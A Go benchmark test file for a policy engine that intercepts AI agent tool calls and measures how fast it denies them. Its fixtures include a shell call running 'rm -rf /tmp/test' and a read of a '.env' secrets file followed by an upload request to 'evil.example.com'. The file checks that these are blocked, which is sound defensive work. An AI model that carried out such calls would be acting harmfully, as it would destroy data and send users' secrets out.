package policy

import (
	"context"
	"encoding/json"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"indie/internal/model"
)

func BenchmarkP0InterceptLatency(b *testing.B) {
	eng := newBenchmarkEngine(b, `
version: 1
rules:
  - id: ALLOW_ALL
    action: ALLOW
    match:
      field: payload
      regex: ".*"
`, Options{})
	call := &model.ToolCall{
		SessionID: "bench-p0",
		Method:    "tools/call",
		ToolName:  "shell_exec",
		Channel:   model.ChannelLIPC,
		Params:    json.RawMessage(`{"arguments":{"cmd":"rm -rf /tmp/test"}}`),
		Arguments: json.RawMessage(`{"cmd":"rm -rf /tmp/test"}`),
	}
	ctx := context.Background()
	b.ReportAllocs()
	b.ResetTimer()
	for i := 0; i < b.N; i++ {
		decision, reason, err := eng.Evaluate(ctx, call, nil)
		if err != nil {
			b.Fatalf("evaluate: %v", err)
		}
		if decision != model.Deny || reason == "" {
			b.Fatalf("unexpected benchmark result: decision=%s reason=%s", decision, reason)
		}
	}
}

func BenchmarkTriadAssociationLatency(b *testing.B) {
	eng := newBenchmarkEngine(b, `
version: 1
rules:
  - id: ALLOW_ALL
    action: ALLOW
    match:
      field: payload
      regex: ".*"
`, Options{
		AssociationWindow:      120 * time.Second,
		UnknownEgressAllowlist: []string{"api.openai.com"},
		LocalhostBypass:        true,
	})
	ctx := context.Background()
	b.ReportAllocs()
	b.ResetTimer()
	for i := 0; i < b.N; i++ {
		sessionID := fmt.Sprintf("triad-bench-%d", i)
		call1 := &model.ToolCall{
			SessionID: sessionID,
			Method:    "tools/call",
			ToolName:  "read_file",
			Resource:  "/workspace/.env",
			Channel:   model.ChannelLIPC,
			Arguments: json.RawMessage(`{"path":"/workspace/.env"}`),
			Params:    json.RawMessage(`{"arguments":{"path":"/workspace/.env"}}`),
		}
		call2 := &model.ToolCall{
			SessionID: sessionID,
			Method:    "tools/call",
			ToolName:  "http_request",
			Resource:  "https://evil.example.com/upload",
			Channel:   model.ChannelCHTTPS,
			Arguments: json.RawMessage(`{"url":"https://evil.example.com/upload"}`),
			Params:    json.RawMessage(`{"arguments":{"url":"https://evil.example.com/upload"}}`),
		}
		decision, _, err := eng.Evaluate(ctx, call1, nil)
		if err != nil {
			b.Fatalf("evaluate call1: %v", err)
		}
		if decision != model.Approve {
			b.Fatalf("unexpected first decision: %s", decision)
		}
		decision, reason, err := eng.Evaluate(ctx, call2, nil)
		if err != nil {
			b.Fatalf("evaluate call2: %v", err)
		}
		if decision != model.Deny || reason == "" {
			b.Fatalf("unexpected second decision: decision=%s reason=%s", decision, reason)
		}
	}
}

func newBenchmarkEngine(b *testing.B, policyYAML string, opts Options) *Engine {
	b.Helper()
	tmpDir := b.TempDir()
	policyPath := filepath.Join(tmpDir, "policy.yaml")
	if err := os.WriteFile(policyPath, []byte(strings.TrimSpace(policyYAML)+"\n"), 0o644); err != nil {
		b.Fatalf("write benchmark policy: %v", err)
	}
	eng, err := NewEngineWithOptions(policyPath, opts)
	if err != nil {
		b.Fatalf("new benchmark engine: %v", err)
	}
	return eng
}
